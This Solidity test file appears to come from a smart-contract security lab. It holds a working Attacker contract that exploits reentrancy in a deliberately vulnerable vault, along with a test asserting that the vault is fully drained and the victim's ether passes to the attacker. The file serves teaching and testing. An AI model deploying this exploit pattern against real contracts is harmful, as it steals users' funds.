// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {ReentrancyVault} from "../src/ReentrancyVault.sol";

// Minimal cheatcode surface; avoids any external dependency so the lab builds
// with a bare solc.
interface Vm {
    function deal(address who, uint256 newBalance) external;
    function prank(address msgSender) external;
}

contract Attacker {
    ReentrancyVault private immutable vault;
    uint256 private chunk;

    constructor(ReentrancyVault _vault) {
        vault = _vault;
    }

    function attack() external payable {
        chunk = msg.value;
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= chunk) {
            vault.withdraw();
        }
    }
}

contract ReentrancyTest {
    Vm private constant vm =
        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 private constant VICTIM_DEPOSIT = 10 ether;
    uint256 private constant ATTACKER_DEPOSIT = 1 ether;

    function test_reentrancyDrainsVault() public {
        ReentrancyVault vault = new ReentrancyVault();

        // A victim funds the vault. `prank` also makes the victim the source
        // of the value, so it needs the balance.
        address victim = address(0xBEEF);
        vm.deal(victim, VICTIM_DEPOSIT);
        vm.prank(victim);
        vault.deposit{value: VICTIM_DEPOSIT}();

        // The attacker deposits and re-enters withdraw() from receive().
        Attacker attacker = new Attacker(vault);
        vm.deal(address(this), ATTACKER_DEPOSIT);
        attacker.attack{value: ATTACKER_DEPOSIT}();

        require(address(vault).balance == 0, "vault not drained");
        require(
            address(attacker).balance == VICTIM_DEPOSIT + ATTACKER_DEPOSIT,
            "attacker did not profit"
        );
    }
}
